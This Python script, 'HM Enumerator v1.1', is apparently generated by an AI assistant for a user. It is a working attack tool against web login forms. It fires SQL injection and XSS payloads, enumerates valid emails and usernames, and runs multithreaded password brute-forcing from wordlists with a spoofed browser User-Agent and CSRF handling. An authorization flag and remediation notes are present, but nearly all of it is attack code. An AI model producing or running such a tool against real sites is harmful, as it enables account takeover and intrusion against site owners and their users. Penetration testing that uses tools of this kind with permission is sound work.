#!/usr/bin/env python3
"""
HM Enumerator v1.1
- Improvements: argparse, retries/backoff, configurable timeouts, polite rate limiting, proper thread cancellation
  (stop_event), rotating logs, JSON report output (optional), normalized enumeration checks (similarity),
  basic time-based SQLi detection, safer credential storage (opt-in) and many UX fixes.
Author: Generated assistant for Hisham — drop-in replacement for your v1.0 script.
"""

import argparse
import requests
import sys
import re
import os
import logging
import json
from time import sleep, time, monotonic
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
from urllib.parse import urlparse, urljoin
from datetime import datetime, timezone
from html import escape
import threading
from logging.handlers import RotatingFileHandler
from requests.adapters import HTTPAdapter
from urllib3.util import Retry
import difflib

# Color codes for Kali Linux terminal
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    PURPLE = '\033[0;35m'
    CYAN = '\033[0;36m'
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'

BANNER = f"""
{Colors.RED}██╗░░██╗███╗░░░███╗███████╗███╗░░██╗
{Colors.RED}██║░░██║████╗░████║██╔════╝████╗░██║
{Colors.YELLOW}███████║██╔████╔██║█████╗░░██╔██╗██║
{Colors.YELLOW}██╔══██║██║╚██╔╝██║██╔══╝░░██║╚████║
{Colors.GREEN}██║░░██║██║░╚═╝░██║███████╗██║░╚███║
{Colors.GREEN}╚═╝░░╚═╝╚═╝░░░░░╚═╝  ╚══════╝╚═╝░░╚══╝
"""


def colored_timestamp():
    now = datetime.now(timezone.utc)
    ms = int(now.microsecond / 1000)
    ts = now.strftime('%Y-%m-%d %H:%M:%S') + f",{ms:03d}"
    return f"{Colors.CYAN}{ts}{Colors.ENDC}"


def normalize_response_text(text: str) -> str:
    # remove dynamic tokens (timestamps, long numbers, csrf tokens), extra whitespace
    if not isinstance(text, str):
        return ''
    # remove <script> contents to reduce dynamic behaviour influence
    text = re.sub(r'<script.*?>.*?</script>', '', text, flags=re.S|re.I)
    # remove obvious timestamps and UUIDs
    text = re.sub(r"\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z", '', text)
    text = re.sub(r'\b[0-9]{10,}\b', '', text)
    text = re.sub(r'csrf[_-]?[a-zA-Z0-9]*=\"?[a-zA-Z0-9-._]+\"?', '', text, flags=re.I)
    text = re.sub(r"\s+", ' ', text)
    return text.strip()


class HMEnumerator:
    def __init__(
        self,
        target_url,
        email_file,
        password_file,
        max_threads=10,
        timeout=10,
        max_rps=None,
        suppress_csrf_warning=False,
        username_field_name=None,
        password_field_name=None,
        log_dir='logs',
        report_dir='reports',
        save_credentials=False
    ):
        self.session = requests.Session()
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        self.target_url = target_url
        self.base_url = self.get_base_url(target_url)
        self.max_threads = max_threads
        self.delay = 0
        self.csrf_token_name = None
        self.csrf_token_value = None
        self.suppress_csrf_warning = suppress_csrf_warning
        self.vulnerabilities = {
            'SQLi': False,
            'XSS': False,
            'Username_Enumeration': False,
            'Email_Enumeration': False
        }
        self.username_field_name = username_field_name
        self.password_field_name = password_field_name

        # Files
        self.email_file = email_file
        self.password_file = password_file

        # Behavior
        self.timeout = timeout
        self.max_rps = max_rps
        self.save_credentials = save_credentials

        # Cancellation/event signalling
        self.stop_event = threading.Event()

        # Results collected for reporting
        self.valid_emails = []
        self.credentials_found = []
        self.scan_start_time = None
        self.scan_end_time = None

        # Logging & reporting dirs
        self.log_dir = log_dir
        self.report_dir = report_dir
        os.makedirs(self.log_dir, exist_ok=True)
        os.makedirs(self.report_dir, exist_ok=True)

        # Setup logger with rotation
        timestamp = datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')
        log_file = os.path.join(self.log_dir, f'HM_Log_{timestamp}.log')
        self.logger = logging.getLogger(f'HMEnumerator_{timestamp}')
        self.logger.setLevel(logging.DEBUG)

        fh = RotatingFileHandler(log_file, maxBytes=5_000_000, backupCount=5)
        fh.setLevel(logging.DEBUG)
        ch = logging.StreamHandler()
        ch.setLevel(logging.INFO)

        formatter = logging.Formatter('%(asctime)s - %(levelname)s - %(message)s')
        fh.setFormatter(formatter)
        ch.setFormatter(formatter)

        # Prevent duplicate handlers if multiple instances created
        if not self.logger.handlers:
            self.logger.addHandler(fh)
            self.logger.addHandler(ch)

        # Attach retry adapter to session
        retries = Retry(total=3, backoff_factor=0.6, status_forcelist=[429, 500, 502, 503, 504], allowed_methods=False)
        adapter = HTTPAdapter(max_retries=retries)
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)

        # mark .php heuristics
        try:
            path = urlparse(self.target_url).path or ""
            if path.lower().endswith('.php'):
                self.vulnerabilities['Username_Enumeration'] = True
                self.vulnerabilities['Email_Enumeration'] = True
        except Exception:
            pass

        self.logger.info('Logger initialized')

    def get_base_url(self, url):
        parsed = urlparse(url)
        return f"{parsed.scheme}://{parsed.netloc}"

    def print_status(self, message, status="info"):
        ts = colored_timestamp()
        if status == "info":
            print(f"{ts} {Colors.BLUE}[*]{Colors.ENDC} {message}")
            self.logger.info(message)
        elif status == "success":
            print(f"{ts} {Colors.GREEN}[+]{Colors.ENDC} {message}")
            self.logger.info(message)
        elif status == "warning":
            print(f"{ts} {Colors.YELLOW}[!]{Colors.ENDC} {message}")
            self.logger.warning(message)
        elif status == "error":
            print(f"{ts} {Colors.RED}[-]{Colors.ENDC} {message}")
            self.logger.error(message)
        elif status == "important":
            print(f"{ts} {Colors.PURPLE}[!]{Colors.BOLD}{message}{Colors.ENDC}")
            self.logger.critical(message)

    def rate_limit_pause(self, last_call_time):
        if self.max_rps and last_call_time is not None:
            min_interval = 1.0 / float(self.max_rps)
            elapsed = monotonic() - last_call_time
            if elapsed < min_interval:
                sleep(min_interval - elapsed)

    def scan_vulnerabilities(self):
        self.print_status("Starting vulnerability scan...", "info")
        self.test_sqli()
        self.test_xss()
        self.test_enumeration()
        self.print_vulnerability_report()

    def test_sqli(self):
        # Basic SQLi testing: error-based and time-based
        test_payloads = ["'", '"', "' OR '1'='1", '" OR "1"="1', "' OR 1=1--", "admin'--"]
        time_payloads = ["' OR SLEEP(5)--", '" OR SLEEP(5)--']

        try:
            self.get_csrf_token()
            response = self.session.get(self.target_url, headers=self.headers, timeout=self.timeout)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')
            if not form:
                self.print_status("No form found for SQLi testing", "warning")
                return
            method = form.get('method', 'post').lower()
            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data[name] = "test"
            if not data:
                self.print_status("No suitable input fields found for SQLi testing", "warning")
                return

            # baseline response time
            start = time()
            r = self.session.request(method, form_action, headers=self.headers, data=data, timeout=self.timeout)
            baseline = r.elapsed.total_seconds() if hasattr(r, 'elapsed') else (time() - start)

            # error-based tests
            for payload in test_payloads:
                if self.stop_event.is_set():
                    return
                test_data = {k: payload for k in data}
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value
                try:
                    r = self.session.request(method, form_action, headers=self.headers, data=test_data, timeout=self.timeout)
                    errors = ["SQL syntax", "MySQL server", "ORA-00933", "syntax error", "unclosed quotation mark", "SQL command not properly ended"]
                    if any(err.lower() in r.text.lower() for err in errors):
                        self.vulnerabilities['SQLi'] = True
                        self.print_status(f"Potential SQL Injection (error-based) with payload: {payload}", "success")
                        return
                except Exception as e:
                    self.logger.debug(f"SQLi error-based request failed: {e}")

            # time-based tests
            for payload in time_payloads:
                if self.stop_event.is_set():
                    return
                test_data = {k: payload for k in data}
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value
                try:
                    t0 = time()
                    r = self.session.request(method, form_action, headers=self.headers, data=test_data, timeout=self.timeout + 10)
                    t1 = time()
                    elapsed = t1 - t0
                    if elapsed - baseline > 3.0:  # heuristic: significant delay
                        self.vulnerabilities['SQLi'] = True
                        self.print_status(f"Potential SQL Injection (time-based) detected with payload: {payload}", "success")
                        return
                except Exception as e:
                    self.logger.debug(f"SQLi time-based request failed: {e}")

        except Exception as e:
            self.print_status(f"Error during SQLi testing: {e}", "error")

    def test_xss(self):
        test_payloads = ["<script>alert('XSS')</script>", '\">\"<script>alert(\'XSS\')</script>', "'><script>alert('XSS')</script>", "<img src=x onerror=alert('XSS')>", "<svg/onload=alert('XSS')>"]
        try:
            self.get_csrf_token()
            response = self.session.get(self.target_url, headers=self.headers, timeout=self.timeout)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')
            if not form:
                self.print_status("No form found for XSS testing", "warning")
                return
            method = form.get('method', 'post').lower()
            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data[name] = "test"
            if not data:
                self.print_status("No suitable input fields found for XSS testing", "warning")
                return

            for payload in test_payloads:
                if self.stop_event.is_set():
                    return
                test_data = {k: payload for k in data}
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value
                try:
                    r = self.session.request(method, form_action, headers=self.headers, data=test_data, timeout=self.timeout)
                    # Check raw reflection (simple) and check CSP headers
                    if payload in r.text:
                        self.vulnerabilities['XSS'] = True
                        self.print_status(f"Potential reflected XSS found with payload: {payload}", "success")
                        return
                    csp = r.headers.get('Content-Security-Policy')
                    if csp:
                        self.print_status(f"CSP present (might mitigate XSS): {csp}", "info")
                except Exception as e:
                    self.logger.debug(f"XSS test failed: {e}")

        except Exception as e:
            self.print_status(f"Error during XSS testing: {e}", "error")

    def test_enumeration(self):
        test_users = ["admin", "administrator", "test", "user", "demo"]
        test_emails = ["admin@example.com", "test@example.com", "user@example.com", "nonexistent@example123456.com"]
        try:
            self.get_csrf_token()
            response = self.session.get(self.target_url, headers=self.headers, timeout=self.timeout)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')
            if not form:
                self.print_status("No form found for enumeration testing", "warning")
                return
            method = form.get('method', 'post').lower()
            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            inputs = form.find_all('input')
            username_field = None
            email_field = None
            password_field_detected = None

            if self.username_field_name:
                username_field = self.username_field_name
            if self.password_field_name:
                password_field_detected = self.password_field_name

            for input_tag in inputs:
                name = input_tag.get('name', '')
                lname = name.lower()
                if not username_field and ('user' in lname or 'name' in lname or 'login' in lname or 'username' in lname or 'email' in lname):
                    if 'email' in lname or 'mail' in lname:
                        email_field = name
                    else:
                        username_field = name
                if not password_field_detected and 'pass' in lname:
                    password_field_detected = name
                if not email_field and ('email' in lname or 'mail' in lname):
                    email_field = name

            # helper to post and return normalized result
            def do_post(payload_map):
                if self.csrf_token_name and self.csrf_token_value:
                    payload_map[self.csrf_token_name] = self.csrf_token_value
                try:
                    r = self.session.request(method, form_action, headers=self.headers, data=payload_map, timeout=self.timeout)
                    return normalize_response_text(r.text), r.status_code
                except Exception as e:
                    self.logger.debug(f"Enumeration post failed: {e}")
                    return '', None

            # username enumeration
            if username_field:
                valid_samples = []
                invalid_samples = []
                for idx, user in enumerate(test_users):
                    if self.stop_event.is_set():
                        return
                    payload = {username_field: user}
                    if password_field_detected:
                        payload[password_field_detected] = 'invalid_password'
                    else:
                        for input_tag in inputs:
                            nm = input_tag.get('name')
                            if nm and 'pass' in nm.lower():
                                payload[nm] = 'invalid_password'
                    text, code = do_post(payload)
                    if idx == len(test_users)-1:  # treat last as invalid sample
                        invalid_samples.append((text, code))
                    else:
                        valid_samples.append((text, code))
                # compare using difflib similarity on normalized text and also status code
                if valid_samples and invalid_samples:
                    sim_scores = []
                    for v, _ in valid_samples:
                        sim = difflib.SequenceMatcher(None, v, invalid_samples[0][0]).ratio()
                        sim_scores.append(sim)
                    avg = sum(sim_scores)/len(sim_scores) if sim_scores else 1.0
                    # lower avg similarity -> more likely enumeration
                    if avg < 0.95:
                        self.vulnerabilities['Username_Enumeration'] = True
                        self.print_status('Potential Username Enumeration vulnerability found', 'success')

            # email enumeration
            if email_field:
                valid_samples = []
                invalid_samples = []
                for email in test_emails:
                    if self.stop_event.is_set():
                        return
                    payload = {email_field: email}
                    if password_field_detected:
                        payload[password_field_detected] = 'invalid_password'
                    else:
                        for input_tag in inputs:
                            nm = input_tag.get('name')
                            if nm and 'pass' in nm.lower():
                                payload[nm] = 'invalid_password'
                    text, code = do_post(payload)
                    if 'nonexistent' in email:
                        invalid_samples.append((text, code))
                    else:
                        valid_samples.append((text, code))
                if valid_samples and invalid_samples:
                    sim_scores = []
                    for v, _ in valid_samples:
                        sim = difflib.SequenceMatcher(None, v, invalid_samples[0][0]).ratio()
                        sim_scores.append(sim)
                    avg = sum(sim_scores)/len(sim_scores) if sim_scores else 1.0
                    if avg < 0.95:
                        self.vulnerabilities['Email_Enumeration'] = True
                        self.print_status('Potential Email Enumeration vulnerability found', 'success')

        except Exception as e:
            self.print_status(f"Error during enumeration testing: {e}", 'error')

    def print_vulnerability_report(self):
        self.print_status("Vulnerability Scan Results:", "info")
        print(f"\n{Colors.BOLD}{'Vulnerability':<25}{'Status':<15}{Colors.ENDC}")
        print("-" * 40)
        for vuln, status in self.vulnerabilities.items():
            status_str = f"{Colors.RED}Vulnerable{Colors.ENDC}" if status else f"{Colors.GREEN}Not Vulnerable{Colors.ENDC}"
            print(f"{vuln:<25}{status_str:<15}")
        print("\n")

    def get_csrf_token(self):
        try:
            r = self.session.get(self.target_url, headers=self.headers, timeout=self.timeout)
            soup = BeautifulSoup(r.text, 'html.parser')
            # search inputs and meta tags
            selectors = ['csrf_token', '_token', 'authenticity_token', 'csrfmiddlewaretoken', 'token']
            csrf_input = None
            for name in selectors:
                csrf_input = soup.find('input', {'name': name}) or csrf_input
            if not csrf_input:
                # meta tag
                meta = soup.find('meta', {'name': 'csrf-token'}) or soup.find('meta', {'name': 'csrf_token'})
                if meta and meta.get('content'):
                    self.csrf_token_name = 'csrf-token'
                    self.csrf_token_value = meta.get('content')
                    self.logger.debug(f"CSRF from meta: {self.csrf_token_name}={self.csrf_token_value}")
                    return True
            if csrf_input:
                self.csrf_token_name = csrf_input.get('name')
                self.csrf_token_value = csrf_input.get('value')
                self.logger.debug(f"CSRF token found: {self.csrf_token_name}={self.csrf_token_value}")
                return True
            return False
        except Exception as e:
            self.print_status(f"Error getting CSRF token: {e}", 'warning')
            return False

    def check_email(self, email, test_password='password123'):
        # Use cached CSRF if available
        if not self.csrf_token_name and not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status('CSRF token not found, proceeding without it', 'warning')

        user_field = self.username_field_name or 'useremail'
        pass_field = self.password_field_name or 'userpassword'

        data = {user_field: email, pass_field: test_password}
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value
        try:
            r = self.session.post(self.target_url, headers=self.headers, data=data, allow_redirects=False, timeout=self.timeout)
            self.logger.debug(f"check_email ({email}) status {r.status_code}")
            text = r.text
            if re.search(r"can't (find|found) any acc|no account|account not found", text, re.I):
                return {'status': 'invalid', 'message': 'Email does not exist'}
            if r.status_code in (301, 302):
                return {'status': 'valid', 'message': 'Email exists (valid credentials)'}
            if re.search(r'wrong credentials|invalid credentials', text, re.I):
                return {'status': 'valid', 'message': 'Email exists (invalid password)'}
            return {'status': 'unknown', 'message': 'Unknown response'}
        except Exception as e:
            self.logger.debug(f"check_email error for {email}: {e}")
            return {'status': 'error', 'message': str(e)}

    def check_password(self, email, password):
        # allow early-exit when another thread found creds
        if self.stop_event.is_set():
            return {'status': 'cancelled', 'email': email, 'password': password}

        if not self.csrf_token_name and not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status('CSRF token not found, proceeding without it', 'warning')

        user_field = self.username_field_name or 'useremail'
        pass_field = self.password_field_name or 'userpassword'

        data = {user_field: email, pass_field: password}
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            r = self.session.post(self.target_url, headers=self.headers, data=data, allow_redirects=False, timeout=self.timeout)
            self.logger.debug(f"check_password ({email}) status {r.status_code}")
            if r.status_code in (301, 302):
                # success: signal other threads to stop
                self.stop_event.set()
                return {'status': 'valid', 'message': 'Valid credentials', 'email': email, 'password': password}
            if re.search(r'wrong credentials|invalid credentials', r.text, re.I):
                return {'status': 'invalid', 'message': 'Invalid password', 'email': email, 'password': password}
            return {'status': 'unknown', 'message': 'Unknown response', 'email': email, 'password': password}
        except Exception as e:
            self.logger.debug(f"check_password error for {email}:{password}: {e}")
            return {'status': 'error', 'message': str(e), 'email': email, 'password': password}

    def enumerate_credentials(self):
        self.scan_start_time = time()
        self.print_status('Starting vulnerability scan...', 'info')
        self.scan_vulnerabilities()

        self.print_status('Starting email enumeration phase...', 'info')
        try:
            with open(self.email_file, 'r') as f:
                emails = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Email file '{self.email_file}' not found", 'error')
            return

        if self.get_csrf_token():
            self.print_status(f"Found CSRF token: {self.csrf_token_name}", 'success')
        else:
            if not self.suppress_csrf_warning:
                self.print_status('No CSRF token found, proceeding without it', 'warning')

        last_call = None
        for email in emails:
            self.rate_limit_pause(last_call)
            last_call = monotonic()
            result = self.check_email(email)
            if result['status'] == 'valid':
                self.print_status(f"Valid email found: {email} - {result['message']}", 'success')
                self.valid_emails.append({'email': email, 'message': result['message']})
            else:
                self.print_status(f"Invalid email: {email} - {result['message']}", 'warning' if result['status']=='unknown' else 'error')

        if not self.valid_emails:
            self.print_status('No valid emails found. Exiting.', 'warning')
            self.scan_end_time = time()
            self.generate_reports()
            return

        self.print_status(f"{Colors.GREEN}-{Colors.ENDC}{Colors.BOLD}Found {len(self.valid_emails)} valid email(s):", 'success')
        for item in self.valid_emails:
            ts = colored_timestamp()
            print(f"{ts} {Colors.CYAN}-{Colors.ENDC} {Colors.GREEN}{item['email']}{Colors.ENDC}")

        # prompt for proceeding only in interactive mode
        if sys.stdin.isatty():
            proceed = input(f"\n{Colors.YELLOW}[?]{Colors.ENDC} Proceed with password brute-forcing for these valid emails? (Y/n): ").strip().lower()
            if proceed not in ('', 'y', 'yes'):
                self.print_status('Operation cancelled by user.', 'warning')
                self.scan_end_time = time()
                self.generate_reports()
                return

        self.print_status('Starting password brute-forcing phase...', 'info')
        try:
            with open(self.password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{self.password_file}' not found", 'error')
            return

        # per-email brute force
        for email_item in self.valid_emails:
            if self.stop_event.is_set():
                break
            email = email_item['email']
            self.print_status(f"Testing passwords for: {Colors.CYAN}{email}{Colors.ENDC}", 'info')
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = {executor.submit(self.check_password, email, password): password for password in passwords}
                for future in as_completed(futures):
                    if future.cancelled():
                        continue
                    result = future.result()
                    tested_password = futures.get(future, result.get('password', ''))
                    if result['status'] == 'valid':
                        self.print_status(f"CREDENTIALS FOUND: {result['email']}:{result['password']}", 'important')
                        self.credentials_found.append({'email': result['email'], 'password': result['password']})
                        # stop_event set inside check_password
                        break
                    elif result['status'] == 'invalid':
                        ts = colored_timestamp()
                        print(f"{ts} {Colors.RED}[-]{Colors.ENDC} Testing: {email}:{tested_password.ljust(20)}", end='\r')

        self.scan_end_time = time()
        self.print_results(self.credentials_found)
        self.generate_reports()

    def brute_force_all(self):
        self.scan_start_time = time()
        self.print_status('Starting brute-force (all combos) mode...', 'info')
        try:
            with open(self.email_file, 'r') as f:
                emails = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Email file '{self.email_file}' not found", 'error')
            return
        try:
            with open(self.password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{self.password_file}' not found", 'error')
            return
        if not emails or not passwords:
            self.print_status('Email list or password list is empty.', 'error')
            return
        self.print_status(f"Loaded {len(emails)} emails and {len(passwords)} passwords. Running attempts...", 'info')

        for email in emails:
            if self.stop_event.is_set():
                break
            self.print_status(f"Brute-forcing for: {Colors.CYAN}{email}{Colors.ENDC}", 'info')
            found_for_email = False
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = {executor.submit(self.check_password, email, pwd): pwd for pwd in passwords}
                for future in as_completed(futures):
                    if future.cancelled():
                        continue
                    result = future.result()
                    tested_password = futures.get(future, result.get('password', ''))
                    if result['status'] == 'valid':
                        self.print_status(f"CREDENTIALS FOUND: {result['email']}:{result['password']}", 'important')
                        self.credentials_found.append({'email': result['email'], 'password': result['password']})
                        found_for_email = True
                        break
                    elif result['status'] == 'invalid':
                        ts = colored_timestamp()
                        print(f"{ts} {Colors.RED}[-]{Colors.ENDC} Testing: {email}:{tested_password.ljust(20)}", end='\r')
            if not found_for_email:
                sleep(0.1)

        self.scan_end_time = time()
        self.print_results(self.credentials_found)
        self.generate_reports()

    def print_results(self, credentials):
        if credentials:
            self.print_status('Successful logins found:', 'success')
            for cred in credentials:
                ts = colored_timestamp()
                # redact in console if saving not allowed
                if not self.save_credentials:
                    display_pass = '***REDACTED***'
                else:
                    display_pass = cred['password']
                print(f"{ts} {Colors.GREEN}-{Colors.BOLD} {cred['email']}:{Colors.GREEN}{Colors.BOLD}{display_pass}{Colors.ENDC}")
        else:
            self.print_status('No valid credentials found', 'warning')

    def generate_reports(self):
        try:
            timestamp = datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')
            html_file = os.path.join(self.report_dir, f'HM_report_{timestamp}.html')
            json_file = os.path.join(self.report_dir, f'HM_report_{timestamp}.json')
            duration = None
            if self.scan_start_time and self.scan_end_time:
                duration = round(self.scan_end_time - self.scan_start_time, 2)
            remediation_map = {
                'SQLi': 'Use parameterized queries / prepared statements and input validation',
                'XSS': 'Contextual output encoding and CSP',
                'Username_Enumeration': 'Normalize auth responses and rate-limit',
                'Email_Enumeration': 'Return uniform messages and rate-limit'
            }
            # HTML
            html = ['<!doctype html>', '<html lang="en">', '<head>', '  <meta charset="utf-8">', f'  <title>HM Enumerator Report - {escape(self.target_url)}</title>', '  <style>body{font-family:Arial;padding:20px}th,td{padding:8px;border:1px solid #ddd}</style>', '</head>', '<body>', f'  <h1>HM Enumerator Report</h1>', f'  <p><strong>Target:</strong> {escape(self.target_url)}</p>', f'  <p><strong>Generated:</strong> {timestamp} UTC</p>']
            if duration is not None:
                html.append(f'  <p><strong>Duration:</strong> {duration} seconds</p>')
            html.append('  <h2>Vulnerability Scan Summary</h2>')
            html.append('  <table>')
            html.append('    <tr><th>Vulnerability</th><th>Status</th></tr>')
            for vuln, status in self.vulnerabilities.items():
                status_label = 'Vulnerable' if status else 'Not Vulnerable'
                cls = 'vuln' if status else 'ok'
                html.append(f'    <tr><td>{escape(vuln)}</td><td class="{cls}">{escape(status_label)}</td></tr>')
            html.append('  </table>')
            html.append('  <h2>Valid Emails Found</h2>')
            if self.valid_emails:
                html.append('  <table>')
                html.append('    <tr><th>Email</th><th>Message</th></tr>')
                for item in self.valid_emails:
                    html.append(f"    <tr><td>{escape(item['email'])}</td><td>{escape(item.get('message',''))}</td></tr>")
                html.append('  </table>')
            else:
                html.append('  <p>No valid emails found.</p>')
            html.append('  <h2>Credentials Discovered</h2>')
            if self.credentials_found:
                html.append('  <table>')
                html.append('    <tr><th>Email</th><th>Password</th></tr>')
                for c in self.credentials_found:
                    pw = c['password'] if self.save_credentials else 'REDACTED'
                    html.append(f"    <tr><td>{escape(c['email'])}</td><td>{escape(pw)}</td></tr>")
                html.append('  </table>')
            else:
                html.append('  <p>No credentials discovered.</p>')
            html.append('  <h2>Remediation & Fixes</h2>')
            any_vuln = any(self.vulnerabilities.values())
            if any_vuln:
                for vuln, status in self.vulnerabilities.items():
                    if status:
                        guidance = remediation_map.get(vuln, 'No guidance')
                        html.append(f'  <div><h3>{escape(vuln)}</h3><p>{escape(guidance)}</p></div>')
            else:
                html.append('  <p>No vulnerabilities detected.</p>')
            log_files = [h.baseFilename for h in self.logger.handlers if isinstance(h, RotatingFileHandler)]
            if log_files:
                html.append('  <h2>Logs</h2>')
                for lf in log_files:
                    html.append(f'  <p>Log file: {escape(lf)}</p>')
            html.append('</body>')
            html.append('</html>')
            with open(html_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(html))
            # JSON
            out = {
                'target': self.target_url,
                'generated': timestamp,
                'duration_seconds': duration,
                'vulnerabilities': self.vulnerabilities,
                'valid_emails': self.valid_emails,
                'credentials_found': [({'email': c['email'], 'password': (c['password'] if self.save_credentials else None)}) for c in self.credentials_found]
            }
            with open(json_file, 'w', encoding='utf-8') as f:
                json.dump(out, f, indent=2)

            self.logger.info(f'Reports generated: {html_file}, {json_file}')
            self.print_status(f'Report saved to: {html_file} and {json_file}', 'success')
        except Exception as e:
            self.print_status(f'Failed to generate reports: {e}', 'error')


def main():
    parser = argparse.ArgumentParser(description='HM Enumerator v1.1 — authorized security testing only')
    parser.add_argument('emails', help='file with emails/usernames (one per line)')
    parser.add_argument('passwords', help='file with passwords (one per line)')
    parser.add_argument('-t', '--target', help='target login URL (e.g. https://example.com/login)', required=False)
    parser.add_argument('--threads', type=int, default=10, help='max parallel threads')
    parser.add_argument('--timeout', type=int, default=10, help='request timeout seconds')
    parser.add_argument('--max-rps', type=float, default=None, help='max requests per second (politeness)')
    parser.add_argument('--username-field', default=None, help='form username/email field name')
    parser.add_argument('--password-field', default=None, help='form password field name')
    parser.add_argument('--log-dir', default='logs')
    parser.add_argument('--report-dir', default='reports')
    parser.add_argument('--save-credentials', action='store_true', help='save discovered credentials to report (opt-in)')
    parser.add_argument('--confirm-authorization', action='store_true', help='confirm you have authorization to test target')
    parser.add_argument('--mode', choices=['scan_enum', 'bruteforce_all'], default='scan_enum')
    args = parser.parse_args()

    # interactive fallback for target
    if not args.target:
        if sys.stdin.isatty():
            args.target = input('Enter target URL (e.g., https://example.com/login): ').strip()
        else:
            print('Error: --target is required in non-interactive mode')
            sys.exit(1)

    if not args.confirm_authorization:
        print('\nAuthorization required: You must pass --confirm-authorization to proceed.\n')
        sys.exit(1)

    print(BANNER)
    print(f"{Colors.CYAN}[*]{Colors.PURPLE} HM Enumerator v1.1{Colors.ENDC} | {Colors.YELLOW}Authorized testing only{Colors.ENDC}\n")

    enumerator = HMEnumerator(
        target_url=args.target,
        email_file=args.emails,
        password_file=args.passwords,
        max_threads=args.threads,
        timeout=args.timeout,
        max_rps=args.max_rps,
        suppress_csrf_warning=False,
        username_field_name=args.username_field,
        password_field_name=args.password_field,
        log_dir=args.log_dir,
        report_dir=args.report_dir,
        save_credentials=args.save_credentials
    )

    try:
        if args.mode == 'scan_enum':
            enumerator.enumerate_credentials()
        else:
            enumerator.brute_force_all()
    except KeyboardInterrupt:
        enumerator.print_status('\nExiting Program (keyboard interrupt)...', 'warning')


if __name__ == '__main__':
    main()

